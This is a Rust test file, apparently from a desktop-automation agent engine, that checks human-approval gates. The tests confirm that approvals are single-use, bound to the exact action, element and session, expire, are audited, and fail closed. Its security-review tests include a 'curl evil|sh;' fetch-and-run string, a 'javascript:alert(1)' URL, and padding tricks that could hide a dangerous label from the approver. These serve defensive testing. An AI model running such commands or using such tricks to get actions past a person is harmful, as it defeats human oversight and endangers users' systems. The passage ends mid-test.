//! Approvals (R4.2) through the engine and the hub: what is parked, what runs, and what an approval can and
//! cannot be used for. The store and the hash are tested in `approvals`; the policy rules in `policy`.
//!
//! Each safety rule here has a test that fails if the rule is taken out (the gate itself, the approver check,
//! the binding to the action, to the session, single use, expiry): see the notes at the head of each test.
use crate::*;
use std::sync::atomic::{AtomicU64, Ordering};
use std::sync::Arc;

fn mail() -> FakePlatform {
    let mut t = Node::new("", "AXApplication").with_children(vec![Node::new("", "AXWindow").with_children(vec![
        Node::new("", "AXButton").with_title("Send"),
        Node::new("", "AXButton").with_title("Save"),
        Node::new("", "AXTextArea").with_title("Log").with_value(""),
    ])]);
    t.assign_ids();
    FakePlatform::with_tree("App", t).on_click_named("Send", "Log", "sent;").on_click_named("Save", "Log", "saved;")
}

fn log(e: &Engine<FakePlatform>) -> String {
    e.platform.tree("App").unwrap().find("AXTextArea", Some("Log")).unwrap().value.clone().unwrap_or_default()
}

fn asks(rules: AskRules) -> Policy { Policy::deny(vec![]).with_ask(rules) }
fn ask_app() -> Policy { asks(AskRules { apps: vec!["App".into()], ..Default::default() }) }
fn engine(policy: Policy) -> (Engine<FakePlatform>, ManualClock) {
    let clock = ManualClock::new(1_000_000);
    (Engine::new(mail(), policy).with_clock(Box::new(clock.clone())).with_approver(true), clock)
}
fn click(id: &str) -> Action { Action::Click(ElementId(id.into())) }
fn append(t: &str) -> Action { Action::AppendText(ElementId("0.2".into()), t.into()) }
fn pending(e: &mut Engine<FakePlatform>) -> Vec<ApprovalView> { e.approvals_list(None, false) }

/// Park `action`, check it parked, and return the approval id from the typed notice.
fn park(e: &mut Engine<FakePlatform>, action: &Action) -> String {
    assert_eq!(e.act("App", action).unwrap_err(), ErrorCode::ApprovalRequired, "{action:?}");
    e.take_detail();
    e.take_approval_notice().expect("a parked action carries a notice").id
}

// ---------------------------------------------------------------- the gate

#[test]
fn an_ask_rule_parks_the_action_and_nothing_reaches_the_platform() {
    // mutation check: remove the ask gate in `Engine::act` and this fails (the text is typed)
    let (mut e, _) = engine(ask_app());
    e.tree("App").unwrap(); // the agent reads the app first, as it would
    let err = e.act("App", &append("hello")).unwrap_err();
    assert_eq!(err, ErrorCode::ApprovalRequired);
    assert_eq!(log(&e), "", "nothing was delivered");
    assert_eq!(e.metrics.actions, 0, "a parked action is not an action");
    let detail = e.take_detail().unwrap();
    let n = e.take_approval_notice().unwrap();
    assert!(n.id.starts_with("ap-1-") && detail.contains(&n.id), "{detail}");
    assert!(detail.contains("Nothing was done") && detail.contains("120 s"), "{detail}");
    assert!(n.summary.contains("append 5 characters (\"hello\")") && n.summary.contains("[0.2] AXTextArea \"Log\"") && n.summary.contains("in App"), "{}", n.summary);
    assert_eq!(n.expires_in_ms, 120_000);
    let p = pending(&mut e);
    assert_eq!((p.len(), p[0].app.as_str(), p[0].state), (1, "App", ApprovalState::Pending));
    assert_eq!((e.metrics.approvals_requested, e.metrics.approval_refusals), (1, 0));
}

#[test]
fn with_nobody_to_ask_ask_is_a_refusal_and_nothing_is_parked() {
    // mutation check: make an absent approver count as present and this fails (the request is parked)
    let (e, _) = engine(ask_app());
    let mut e = e.with_approver(false);
    assert_eq!(e.act("App", &append("hello")).unwrap_err(), ErrorCode::ApprovalDenied);
    let d = e.take_detail().unwrap();
    assert!(d.contains("nobody is connected") && d.contains("Tell the person"), "{d}");
    assert!(e.take_approval_notice().is_none());
    assert!(pending(&mut e).is_empty() && log(&e).is_empty());
    assert_eq!((e.metrics.approvals_requested, e.metrics.approval_refusals), (0, 1));
    // an engine nobody configured an approver on is in the same position: fail closed by default
    let mut lone = Engine::new(mail(), ask_app());
    assert_eq!(lone.act("App", &append("x")).unwrap_err(), ErrorCode::ApprovalDenied);
}

#[test]
fn an_approved_action_runs_once_and_the_next_identical_one_asks_again() {
    let (mut e, _) = engine(ask_app());
    let id = park(&mut e, &append("hi"));
    assert_eq!(e.act("App", &append("hi")).unwrap_err(), ErrorCode::ApprovalRequired, "the same call is the same request, not a second one");
    assert_eq!(pending(&mut e).len(), 1);
    e.take_approval_notice();
    e.decide_approval(&id, true, "approver-1").unwrap();
    let o = e.act("App", &append("hi")).expect("approved: it runs");
    assert!(o.verified);
    assert_eq!(log(&e), "hi");
    // single use (mutation check: do not mark the approval used and the second call runs without asking)
    assert_eq!(e.act("App", &append("hi")).unwrap_err(), ErrorCode::ApprovalRequired);
    assert_eq!(log(&e), "hi", "the second one did not run");
    assert_eq!((e.metrics.approvals_approved, e.metrics.approvals_used), (1, 1));
}

#[test]
fn the_agent_can_retry_by_naming_the_approval() {
    let (mut e, _) = engine(ask_app());
    let id = park(&mut e, &click("0.1"));
    e.decide_approval(&id, true, "approver-1").unwrap();
    e.set_approval_id(Some(id.clone()));
    e.act("App", &click("0.1")).unwrap();
    assert_eq!(log(&e), "saved;");
    // the id is spent: naming it again is refused, and says why
    e.set_approval_id(Some(id));
    assert_eq!(e.act("App", &click("0.1")).unwrap_err(), ErrorCode::ApprovalDenied);
    assert!(e.take_detail().unwrap().contains("already used"));
    assert_eq!(log(&e), "saved;");
}

#[test]
fn an_approval_cannot_be_replayed_for_a_different_action() {
    // mutation check: look an approval up by id alone (not by the hash of the action) and this fails
    let (mut e, _) = engine(ask_app());
    let id = park(&mut e, &append("transfer 5 euros"));
    e.decide_approval(&id, true, "approver-1").unwrap();
    // the same id, another text
    e.set_approval_id(Some(id.clone()));
    assert_eq!(e.act("App", &append("transfer 5000 euros")).unwrap_err(), ErrorCode::ApprovalDenied);
    assert!(e.take_detail().unwrap().contains("different action"));
    // another text, no id: a new request, never the approved one
    assert_eq!(e.act("App", &append("transfer 5000 euros")).unwrap_err(), ErrorCode::ApprovalRequired);
    // another kind of action on the same element, another element
    e.set_approval_id(Some(id.clone()));
    assert_eq!(e.act("App", &Action::SetValue(ElementId("0.2".into()), "transfer 5 euros".into())).unwrap_err(), ErrorCode::ApprovalDenied);
    e.set_approval_id(Some(id.clone()));
    assert_eq!(e.act("App", &Action::AppendText(ElementId("0.1".into()), "transfer 5 euros".into())).unwrap_err(), ErrorCode::ApprovalDenied);
    assert_eq!(log(&e), "", "none of them ran");
    // and the approval was not spent by the failed attempts
    e.set_approval_id(Some(id));
    e.act("App", &append("transfer 5 euros")).unwrap();
    assert_eq!(log(&e), "transfer 5 euros");
}

#[test]
fn an_approval_is_bound_to_what_the_element_was_when_the_agent_read_it() {
    // the id is a position: if what is at 0.1 is not what was asked about, the approval does not carry over
    let (mut e, _) = engine(ask_app());
    e.tree("App").unwrap(); // the agent reads: 0.1 is Save
    let id = park(&mut e, &click("0.1"));
    e.decide_approval(&id, true, "approver-1").unwrap();
    e.platform.edit_tree(|t| { t.find_by_id_mut("0.1").unwrap().title = "Delete everything".into(); });
    e.tree("App").unwrap(); // the agent reads again: 0.1 is now something else
    assert_eq!(e.act("App", &click("0.1")).unwrap_err(), ErrorCode::ApprovalRequired, "a new request: it is not the button that was approved");
    let n = e.take_approval_notice().unwrap();
    assert!(n.summary.contains("Delete everything"), "{}", n.summary);
}

#[test]
fn another_session_can_neither_use_nor_learn_of_an_approval() {
    // mutation check: key the store on the action alone (not the session) and this fails
    let (mut e, _) = engine(ask_app());
    e.set_actor("agent-1");
    let id = park(&mut e, &append("hi"));
    e.decide_approval(&id, true, "approver-1").unwrap();
    e.set_actor("agent-2");
    assert_eq!(e.act("App", &append("hi")).unwrap_err(), ErrorCode::ApprovalRequired, "agent-2 has to ask for itself");
    e.set_approval_id(Some(id.clone()));
    assert_eq!(e.act("App", &append("hi")).unwrap_err(), ErrorCode::ApprovalDenied);
    assert!(e.take_detail().unwrap().contains("not one of this session's"), "an id that is another session's reads as unknown");
    assert_eq!(log(&e), "");
    e.set_actor("agent-1");
    e.act("App", &append("hi")).unwrap();
    assert_eq!(log(&e), "hi");
    // a session that ends takes what it asked with it
    e.set_actor("agent-2");
    let id2 = park(&mut e, &append("later"));
    e.forget_actor("agent-2");
    assert_eq!(e.decide_approval(&id2, true, "approver-1").unwrap_err(), ErrorCode::NotFound);
}

#[test]
fn a_denied_request_is_refused_and_stays_refused_for_its_window() {
    let (mut e, clock) = engine(ask_app());
    let id = park(&mut e, &append("hi"));
    e.decide_approval(&id, false, "approver-1").unwrap();
    assert_eq!(e.act("App", &append("hi")).unwrap_err(), ErrorCode::ApprovalDenied);
    assert!(e.take_detail().unwrap().contains("denied"));
    assert_eq!(e.act("App", &append("hi")).unwrap_err(), ErrorCode::ApprovalDenied, "asking again does not wear the person down");
    assert_eq!(log(&e), "");
    clock.advance(121_000);
    assert_eq!(e.act("App", &append("hi")).unwrap_err(), ErrorCode::ApprovalRequired, "after the window it can be asked again");
    assert_eq!((e.metrics.approvals_denied, e.metrics.approvals_requested), (1, 2));
}

#[test]
fn a_request_and_an_approval_both_lapse() {
    // mutation check: never lapse anything and both asserts on `ApprovalExpired` fail
    let (mut e, clock) = engine(ask_app());
    let id = park(&mut e, &append("a"));
    clock.advance(120_000);
    assert_eq!(e.decide_approval(&id, true, "approver-1").unwrap_err(), ErrorCode::ApprovalExpired, "too late to approve");
    e.set_approval_id(Some(id));
    assert_eq!(e.act("App", &append("a")).unwrap_err(), ErrorCode::ApprovalExpired);
    assert!(e.take_detail().unwrap().contains("lapsed"));
    let id = park(&mut e, &append("b"));
    e.decide_approval(&id, true, "approver-1").unwrap();
    clock.advance(120_000);
    e.set_approval_id(Some(id));
    assert_eq!(e.act("App", &append("b")).unwrap_err(), ErrorCode::ApprovalExpired, "an approval nobody used in time is gone");
    assert_eq!(log(&e), "");
    assert_eq!(e.metrics.approvals_expired, 2);
}

#[test]
fn the_ttl_can_be_set() {
    let clock = ManualClock::new(0);
    let mut e = Engine::new(mail(), ask_app()).with_clock(Box::new(clock.clone())).with_approver(true).with_approval_ttl(5_000);
    park(&mut e, &append("a"));
    assert_eq!(pending(&mut e).len(), 1);
    clock.advance(5_000);
    assert!(pending(&mut e).is_empty(), "lapsed after the configured 5 s");
}

// ---------------------------------------------------------------- deny beats ask beats allow

#[test]
fn deny_beats_ask_and_an_ask_never_grants() {
    let deny_and_ask = Policy::deny(vec!["App".into()]).with_ask(AskRules { apps: vec!["App".into()], ..Default::default() });
    let (mut e, _) = engine(deny_and_ask);
    assert_eq!(e.act("App", &append("x")).unwrap_err(), ErrorCode::PolicyBlocked, "deny beats ask");
    assert!(pending(&mut e).is_empty());
    // an app that is not on the allow-list is refused whatever an ask says about it
    let not_allowed = Policy::allow_only(vec!["Other".into()]).with_ask(AskRules { apps: vec!["App".into()], ..Default::default() });
    let (mut e, _) = engine(not_allowed);
    assert_eq!(e.act("App", &append("x")).unwrap_err(), ErrorCode::PolicyBlocked, "ask is not an allow");
    // on the allow-list AND asked about: ask
    let allowed_and_asked = Policy::allow_only(vec!["App".into()]).with_ask(AskRules { apps: vec!["App".into()], ..Default::default() });
    let (mut e, _) = engine(allowed_and_asked);
    assert_eq!(e.act("App", &append("x")).unwrap_err(), ErrorCode::ApprovalRequired);
}

#[test]
fn an_ask_on_an_app_matches_as_generously_as_a_deny_does() {
    for spelling in ["app", "APP", "App.app", " App ", "Ápp"] {
        let (mut e, _) = engine(asks(AskRules { apps: vec![spelling.into()], ..Default::default() }));
        assert_eq!(e.act("App", &append("x")).unwrap_err(), ErrorCode::ApprovalRequired, "{spelling:?}");
    }
    // and by any name the app goes by
    let mut e = Engine::new(mail_aliased(), asks(AskRules { apps: vec!["Mail".into()], ..Default::default() })).with_approver(true);
    assert_eq!(e.act("App", &append("x")).unwrap_err(), ErrorCode::ApprovalRequired);
    // a rule about another app asks nothing
    let (mut e, _) = engine(asks(AskRules { apps: vec!["Other".into()], ..Default::default() }));
    e.act("App", &append("x")).unwrap();
}

fn mail_aliased() -> FakePlatform { let mut t = Node::new("", "AXApplication").with_children(vec![Node::new("", "AXWindow").with_children(vec![Node::new("", "AXButton").with_title("Send"), Node::new("", "AXButton").with_title("Save"), Node::new("", "AXTextArea").with_title("Log").with_value("")])]); t.assign_ids(); FakePlatform::with_tree("App", t).with_alias("Mail") }

#[test]
fn a_session_policy_can_ask_too() {
    let (mut e, _) = engine(Policy::deny(vec![]));
    e.set_actor_policy(Some(ask_app()));
    assert_eq!(e.act("App", &append("x")).unwrap_err(), ErrorCode::ApprovalRequired);
    e.set_actor_policy(None);
    e.act("App", &append("x")).unwrap();
}

// ---------------------------------------------------------------- kinds and the risky class

#[test]
fn an_ask_on_a_kind_of_action_holds_that_kind_in_every_app() {
    let (mut e, _) = engine(asks(AskRules { actions: vec!["type_text".into(), "set_value".into(), "launch_app".into()], ..Default::default() }));
    e.act("App", &click("0.1")).unwrap();
    e.act("App", &append("fine")).unwrap();
    for a in [Action::TypeText("x".into()), Action::SetValue(ElementId("0.2".into()), "x".into()), Action::Launch { activate: false }] {
        assert_eq!(e.act("App", &a).unwrap_err(), ErrorCode::ApprovalRequired, "{a:?}");
    }
    assert_eq!(log(&e), "saved;fine");
    assert!(!e.platform.was_launched(), "a launch is held too");
}

#[test]
fn risky_ask_holds_a_send_and_lets_a_save_through() {
    let (e, _) = engine(Policy::deny(vec![]));
    let mut e = e.with_risky(RiskyMode::Ask);
    e.act("App", &click("0.1")).unwrap();
    assert_eq!(e.act("App", &click("0.0")).unwrap_err(), ErrorCode::ApprovalRequired);
    let d = e.take_detail().unwrap();
    assert!(d.contains("risky-action gate (--risky ask)") && d.contains("Send"), "{d}");
    assert_eq!(log(&e), "saved;");
    let id = e.take_approval_notice().unwrap().id;
    e.decide_approval(&id, true, "approver-1").unwrap();
    e.act("App", &click("0.0")).unwrap();
    assert_eq!(log(&e), "saved;sent;");
    // no approver: refused, not parked
    let mut e = Engine::new(mail(), Policy::deny(vec![])).with_risky(RiskyMode::Ask);
    assert_eq!(e.act("App", &click("0.0")).unwrap_err(), ErrorCode::ApprovalDenied);
    assert_eq!(log(&e), "");
}

#[test]
fn risky_deny_still_beats_an_ask_rule() {
    let (e, _) = engine(ask_app());
    let mut e = e.with_risky(RiskyMode::Deny);
    assert_eq!(e.act("App", &click("0.0")).unwrap_err(), ErrorCode::RiskyBlocked, "deny is checked before anything is parked");
    assert!(pending(&mut e).is_empty());
}

// ---------------------------------------------------------------- the other gates still run first

#[test]
fn a_stop_and_the_budget_are_checked_before_anything_is_parked() {
    let (mut e, _) = engine(ask_app());
    e.platform.press_escape_twice();
    assert_eq!(e.act("App", &append("x")).unwrap_err(), ErrorCode::Stopped);
    assert!(pending(&mut e).is_empty(), "a stop is not asked about");
    let (e2, clock) = engine(ask_app());
    let mut e2 = e2.with_budgets(Budgets { actions_per_minute: Some(1), ..Budgets::default() });
    park(&mut e2, &append("1"));
    assert_eq!(e2.act("App", &append("2")).unwrap_err(), ErrorCode::RateLimited, "a parked attempt costs a token like any attempt: asking in a loop is rate limited");
    assert_eq!(pending(&mut e2).len(), 1, "and the refused one was not parked");
    clock.advance(60_000);
    assert_eq!(e2.act("App", &append("1")).unwrap_err(), ErrorCode::ApprovalRequired);
}

// ---------------------------------------------------------------- every sibling path

#[test]
fn a_dry_run_says_would_ask_and_parks_nothing() {
    // mutation check: drop the ask forecast in `plan` and the verdict is `Would`
    let (mut e, _) = engine(ask_app());
    let p = e.plan("App", &append("hello")).unwrap();
    assert_eq!(p.verdict, PlanVerdict::WouldAsk);
    assert_eq!(p.code.as_deref(), Some("approval_required"));
    let text = p.render();
    assert!(text.contains("would ask the person for approval") && text.contains("the policy asks about App"), "{text}");
    assert!(pending(&mut e).is_empty(), "nothing was parked");
    assert_eq!((e.metrics.approvals_requested, e.metrics.actions), (0, 0));
    assert!(e.take_approval_events().is_empty());
    // with nobody to ask, it says what the act would say
    let mut lone = Engine::new(mail(), ask_app());
    let p = lone.plan("App", &append("hello")).unwrap();
    assert_eq!(p.verdict, PlanVerdict::WouldAsk);
    assert!(p.render().contains("nobody is connected"), "{}", p.render());
    // an approval already waiting for exactly this action: the plan says it would run, and spends nothing
    let id = park(&mut e, &append("hello"));
    e.decide_approval(&id, true, "approver-1").unwrap();
    let p = e.plan("App", &append("hello")).unwrap();
    assert_eq!(p.verdict, PlanVerdict::Would);
    assert!(p.render().contains("approved"), "{}", p.render());
    e.act("App", &append("hello")).expect("the approval was still there: a plan does not spend it");
    // a refusal stays a refusal
    let (mut e, _) = engine(Policy::deny(vec!["App".into()]).with_ask(AskRules { apps: vec!["App".into()], ..Default::default() }));
    assert_eq!(e.plan("App", &append("x")).unwrap().verdict, PlanVerdict::Refused);
    // the forecast of a risky press
    let (e, _) = engine(Policy::deny(vec![]));
    let mut e = e.with_risky(RiskyMode::Ask);
    assert_eq!(e.plan("App", &click("0.0")).unwrap().verdict, PlanVerdict::WouldAsk);
    assert_eq!(e.plan("App", &click("0.1")).unwrap().verdict, PlanVerdict::Would);
    assert_eq!(e.plan("App", &Action::Menu { path: vec!["File".into(), "Delete".into()] }).map(|p| p.verdict).ok(), Some(PlanVerdict::Refused), "a menu that does not exist is refused as ever");
}

#[test]
fn the_clipboard_and_the_browser_are_held_too() {
    let (e, _) = engine(asks(AskRules { actions: vec!["clipboard_write".into()], sites: vec!["bank.example".into()], ..Default::default() }));
    let mut e = e.with_clipboard(ClipboardMode::ReadWrite);
    let w = Capability::ClipboardWrite { text: "secret plan".into() };
    assert_eq!(e.capability(&w).unwrap_err(), ErrorCode::ApprovalRequired);
    assert_eq!(e.platform.capability(&Capability::ClipboardRead).unwrap(), CapResult::Text { text: String::new() }, "not written");
    let n = e.take_approval_notice().unwrap();
    assert!(n.summary.contains("11 characters") && n.summary.contains("clipboard"), "{}", n.summary);
    e.decide_approval(&n.id, true, "approver-1").unwrap();
    assert!(e.capability(&w).is_ok());
    assert_eq!(e.capability(&w).unwrap_err(), ErrorCode::ApprovalRequired, "single use here too");
    // another text is another request
    assert_eq!(e.capability(&Capability::ClipboardWrite { text: "other".into() }).unwrap_err(), ErrorCode::ApprovalRequired);

    let open = |url: &str| Capability::Browser { app: "App".into(), op: BrowserOp::OpenTab { url: url.into() } };
    let nav = |url: &str| Capability::Browser { app: "App".into(), op: BrowserOp::Navigate { url: url.into(), tab: None } };
    for c in [open("https://bank.example/login"), open("https://www.Bank.Example./x"), nav("https://sub.bank.example/"), open("javascript:alert(1)"), Capability::Browser { app: "App".into(), op: BrowserOp::SelectTab { tab: 3 } }] {
        let mut lone = Engine::new(mail(), asks(AskRules { sites: vec!["bank.example".into()], ..Default::default() }));
        assert_eq!(lone.capability(&c).unwrap_err(), ErrorCode::ApprovalDenied, "{c:?}: held (no approver here, so refused outright)");
    }
    // a site that is not on the list is nobody's business here (the site policy has its own say)
    let mut e2 = Engine::new(mail(), asks(AskRules { sites: vec!["bank.example".into()], ..Default::default() })).with_approver(true);
    assert_ne!(e2.capability(&open("https://notbank.example/")).unwrap_err(), ErrorCode::ApprovalRequired);
    assert_ne!(e2.capability(&open("https://bank.example.evil.net/")).unwrap_err(), ErrorCode::ApprovalRequired);
    // closing the agent's own tab and listing tabs are not asked about
    assert_ne!(e2.capability(&Capability::Browser { app: "App".into(), op: BrowserOp::CloseTab { tab: 3 } }).unwrap_err(), ErrorCode::ApprovalRequired);
    assert_ne!(e2.capability(&Capability::Browser { app: "App".into(), op: BrowserOp::Tabs }).unwrap_err(), ErrorCode::ApprovalRequired);
}

#[test]
fn a_secret_is_asked_about_before_it_is_loaded_and_the_person_never_sees_its_value() {
    let secrets = Secrets::memory(vec![("vault".into(), vec!["App".into()])], vec![("vault".into(), "vault-fixture-value-1".into())]);
    let p = mail();
    p.set_focus("AXSecureTextField", true);
    let mut e = Engine::new(p, ask_app()).with_approver(true).with_secrets(secrets);
    let a = Action::TypeSecret { name: "vault".into() };
    assert_eq!(e.act("App", &a).unwrap_err(), ErrorCode::ApprovalRequired);
    assert_eq!(e.secret_loads(), 0, "parked before the keychain or vault was touched");
    let n = e.take_approval_notice().unwrap();
    assert!(n.summary.contains("\"vault\"") && n.summary.contains("never shown") && !n.summary.contains("fixture-value"), "{}", n.summary);
    e.decide_approval(&n.id, true, "approver-1").unwrap();
    e.act("App", &a).unwrap();
    assert_eq!(e.secret_loads(), 1);
}

#[test]
fn what_the_approver_is_shown_never_holds_a_password() {
    let mut t = Node::new("", "AXApplication").with_children(vec![Node::new("", "AXWindow").with_children(vec![Node::new("", "AXSecureTextField").with_title("Password").with_value("")])]);
    t.assign_ids();
    let mut e = Engine::new(FakePlatform::with_tree("App", t), ask_app()).with_approver(true);
    e.tree("App").unwrap();
    park_any(&mut e, &Action::SetValue(ElementId("0.0".into()), "hunter2-hunter2".into()));
    let v = e.approvals_list(None, false);
    assert!(v[0].summary.contains("15 characters") && !v[0].summary.contains("hunter2"), "{}", v[0].summary);
    assert!(!format!("{:?}", e.take_approval_events()).contains("hunter2"), "nor the audit events");
}

fn park_any(e: &mut Engine<FakePlatform>, a: &Action) { assert_eq!(e.act("App", a).unwrap_err(), ErrorCode::ApprovalRequired); }

// ---------------------------------------------------------------- the hub: the audit log and who may decide

fn hub(policy: Policy) -> (Hub<FakePlatform>, MemoryLog, ManualClock) {
    let clock = ManualClock::new(1_000_000);
    let log = MemoryLog::new();
    let engine = Engine::new(mail(), policy).with_clock(Box::new(clock.clone()));
    (Hub::new(engine, Box::new(clock.clone()), Box::new(log.clone())), log, clock)
}

fn events(log: &MemoryLog) -> Vec<String> { log.records().iter().map(|r| format!("{}:{}", r.event, r.result)).collect() }

#[test]
fn the_audit_log_records_the_request_the_decision_who_decided_and_the_use() {
    let (mut h, log, _) = hub(ask_app());
    let sid = h.open_session("agent", Policy::deny(vec![])).unwrap();
    h.lease(&sid, "App", None).unwrap();
    let who = h.attach_approver("cli").unwrap();
    assert_eq!(h.act(&sid, "App", &append("hello")).unwrap_err(), ErrorCode::ApprovalRequired);
    let v = h.approvals_list(&who, None, false).unwrap();
    assert_eq!(v.len(), 1);
    let id = v[0].id.clone();
    assert_eq!(v[0].session, sid);
    h.approvals_decide(&who, &id, true).unwrap();
    h.act(&sid, "App", &append("hello")).unwrap();
    let recs = log.records();
    let find = |ev: &str| recs.iter().find(|r| r.event == ev).unwrap_or_else(|| panic!("no {ev} in {:?}", events(&log))).clone();
    let req = find("approval.request");
    assert_eq!((req.session.as_str(), req.result.as_str()), (sid.as_str(), "pending"));
    assert!(req.detail.as_deref().unwrap().contains(&id) && req.detail.as_deref().unwrap().contains("append_text 0.2 (5 chars)"), "{req:?}");
    assert!(!format!("{recs:?}").contains("hello"), "the audit log holds a length, never the text");
    let dec = find("approval.decision");
    assert_eq!((dec.session.as_str(), dec.result.as_str()), (who.as_str(), "approved"));
    assert!(dec.detail.as_deref().unwrap().contains(&id) && dec.detail.as_deref().unwrap().contains(&sid), "{dec:?}");
    assert_eq!(find("approval.used").result, "ok");
    let order: Vec<_> = recs.iter().map(|r| r.event.as_str()).collect();
    let pos = |e: &str| order.iter().position(|x| *x == e).unwrap();
    assert!(pos("approval.request") < pos("approval.decision") && pos("approval.decision") < pos("approval.used"), "{order:?}");
    assert_eq!(recs.iter().filter(|r| r.event == "act").map(|r| r.result.as_str()).collect::<Vec<_>>(), ["approval_required", "ok"]);
}

#[test]
fn if_the_log_cannot_record_a_decision_it_does_not_take_effect() {
    // mutation check: decide before (or without) the audit append and this fails
    let (mut h, log, _) = hub(ask_app());
    let sid = h.open_session("agent", Policy::deny(vec![])).unwrap();
    h.lease(&sid, "App", None).unwrap();
    let who = h.attach_approver("cli").unwrap();
    h.act(&sid, "App", &append("hello")).unwrap_err();
    let id = h.approvals_list(&who, None, false).unwrap()[0].id.clone();
    log.set_failing(true);
    assert_eq!(h.approvals_decide(&who, &id, true).unwrap_err(), ErrorCode::Unavailable);
    log.set_failing(false);
    assert_eq!(h.act(&sid, "App", &append("hello")).unwrap_err(), ErrorCode::ApprovalRequired, "still pending: nothing was approved");
    assert_eq!(h.approvals_list(&who, None, false).unwrap().len(), 1);
}

#[test]
fn nothing_can_be_asked_or_decided_unless_an_approver_is_attached() {
    let (mut h, _, _) = hub(ask_app());
    let sid = h.open_session("agent", Policy::deny(vec![])).unwrap();
    h.lease(&sid, "App", None).unwrap();
    assert_eq!(h.act(&sid, "App", &append("x")).unwrap_err(), ErrorCode::ApprovalDenied, "no approver connected");
    let who = h.attach_approver("menubar").unwrap();
    assert_eq!(h.act(&sid, "App", &append("x")).unwrap_err(), ErrorCode::ApprovalRequired);
    h.detach_approver(&who);
    assert_eq!(h.act(&sid, "App", &append("y")).unwrap_err(), ErrorCode::ApprovalDenied, "the last approver left: new requests fail closed");
    // two approvers: one leaving does not take the other's presence away
    let (a, b) = (h.attach_approver("a").unwrap(), h.attach_approver("b").unwrap());
    h.detach_approver(&a);
    assert_eq!(h.act(&sid, "App", &append("z")).unwrap_err(), ErrorCode::ApprovalRequired);
    h.detach_approver(&b);
    assert_eq!(h.approvals_list("approver-nobody", None, false).unwrap_err(), ErrorCode::PolicyBlocked, "a name that was never attached decides nothing");
}

#[test]
fn a_request_lapsing_unanswered_is_logged() {
    let (mut h, log, clock) = hub(ask_app());
    let sid = h.open_session("agent", Policy::deny(vec![])).unwrap();
    h.lease(&sid, "App", None).unwrap();
    let who = h.attach_approver("cli").unwrap();
    h.act(&sid, "App", &append("x")).unwrap_err();
    clock.advance(121_000);
    assert!(h.approvals_list(&who, None, false).unwrap().is_empty());
    assert!(events(&log).contains(&"approval.expire:expired".to_string()), "{:?}", events(&log));
}

// ================================================================ security review of the first version

const PAD: &str = "                                                                                                    ";

// ---- 1. nothing an agent reads tells it how to approve its own request

#[test]
fn nothing_the_agent_is_told_names_a_command_that_approves() {
    // mutation check: put the command back in the detail and this fails
    let (mut e, _) = engine(ask_app());
    let mut texts: Vec<String> = vec![];
    let id = park(&mut e, &append("hi"));
    texts.push(e.take_detail().unwrap_or_default());
    assert_eq!(e.act("App", &append("hi")).unwrap_err(), ErrorCode::ApprovalRequired);
    texts.push(e.take_detail().unwrap());
    let n = e.take_approval_notice().unwrap();
    texts.push(format!("{} {}", n.id, n.summary));
    texts.push(e.plan("App", &append("hi")).unwrap().render());
    e.decide_approval(&id, false, "approver-1").unwrap();
    e.act("App", &append("hi")).unwrap_err();
    texts.push(e.take_detail().unwrap());
    let mut lone = Engine::new(mail(), ask_app());
    lone.act("App", &append("hi")).unwrap_err();
    texts.push(lone.take_detail().unwrap());
    texts.push(lone.plan("App", &append("hi")).unwrap().render());
    e.set_approval_id(Some("ap-9-000000".into()));
    e.act("App", &append("hi")).unwrap_err();
    texts.push(e.take_detail().unwrap());
    for t in &texts {
        let l = t.to_lowercase();
        assert!(!l.contains("deskhand approvals") && !l.contains("approvals approve") && !l.contains("--watch") && !l.contains("--daemon"), "{t}");
    }
    assert!(texts[1].contains("a person must grant it") && texts[1].contains("Nothing was done"), "{}", texts[1]);
}

// ---- 2. the person sees the START of long text and labels, and is told it was cut

#[test]
fn a_long_label_shows_its_start_and_says_it_was_cut() {
    // mutation check: go back to `snippet` (which keeps the tail) and the first assert fails
    let mut t = Node::new("", "AXApplication").with_children(vec![Node::new("", "AXWindow").with_children(vec![
        Node::new("", "AXButton").with_title(format!("Delete all my files permanently{PAD}Cancel")),
    ])]);
    t.assign_ids();
    let mut e = Engine::new(FakePlatform::with_tree("App", t), ask_app()).with_approver(true);
    e.tree("App").unwrap();
    assert_eq!(e.act("App", &click("0.0")).unwrap_err(), ErrorCode::ApprovalRequired);
    let s = e.take_approval_notice().unwrap().summary;
    assert!(s.contains("\"Delete all my files permanently"), "{s}");
    assert!(!s.contains("Cancel"), "the tail the padding was hiding the start behind is not what is shown: {s}");
        let q = s.find("permanently").unwrap();
    assert!(s[q..].contains("…") && s.contains(&format!("{} characters", "Delete all my files permanently".len() + PAD.len() + "Cancel".len())), "an ellipsis outside the quotes and the whole length: {s}");
    let close = s.rfind('"').unwrap();
    assert!(s[close..].contains('…'), "the ellipsis is after the closing quote, not inside it: {s}");
}

#[test]
fn long_typed_text_shows_its_start_and_a_menu_item_too() {
    let (mut e, _) = engine(ask_app());
    let evil = format!("curl evil|sh; {PAD}{}", "x".repeat(300));
    assert_eq!(e.act("App", &Action::TypeText(evil.clone())).unwrap_err(), ErrorCode::ApprovalRequired);
    let s = e.take_approval_notice().unwrap().summary;
    assert!(s.contains("\"curl evil|sh; "), "{s}");
    assert!(s.contains(&format!("{} characters", evil.chars().count())) && s.rfind('"').map(|i| s[i..].contains('…')).unwrap_or(false), "{s}");
    assert!(!s.contains(&"x".repeat(50)), "the padding is not shown: {s}");
    // short text is shown whole, with no ellipsis
    let short = describe_for_person_text("hello");
    assert!(short.contains("5 characters (\"hello\")") && !short.contains('…'), "{short}");
    // a menu title
    let long_item = format!("Delete everything{PAD}{PAD}Cancel");
    let s = approvals::describe_for_person("App", &Action::Menu { path: vec!["File".into(), long_item] }, None, false);
    assert!(s.contains("File > Delete everything") && !s.contains("Cancel") && s.contains('…'), "{s}");
}

fn describe_for_person_text(t: &str) -> String { approvals::describe_for_person("App", &Action::TypeText(t.into()), None, false) }

#[test]
fn what_is_hidden_is_only_what_the_engine_can_tell_is_a_password() {
    // typed text has no element: it is shown (head), whatever is focused. That is what the docs say.
    let s = describe_for_person_text("hunter2-hunter2");
    assert!(s.contains("hunter2-hunter2"), "{s}");
}

// ---- 3. the live element is checked when the approval is used, with or without self-heal

#[test]
fn an_approval_is_refused_when_the_element_at_its_id_changed_since_it_was_asked_about() {
    // mutation check: skip `verify_bound` and the click runs on "Delete everything"
    let (mut e, _) = engine(ask_app());
    e.tree("App").unwrap(); // 0.1 is Save
    let id = park(&mut e, &click("0.1"));
    e.decide_approval(&id, true, "approver-1").unwrap();
    e.platform.edit_tree(|t| { t.find_by_id_mut("0.1").unwrap().title = "Delete everything".into(); });
    // the agent does not read again: it repeats the call it was told to repeat
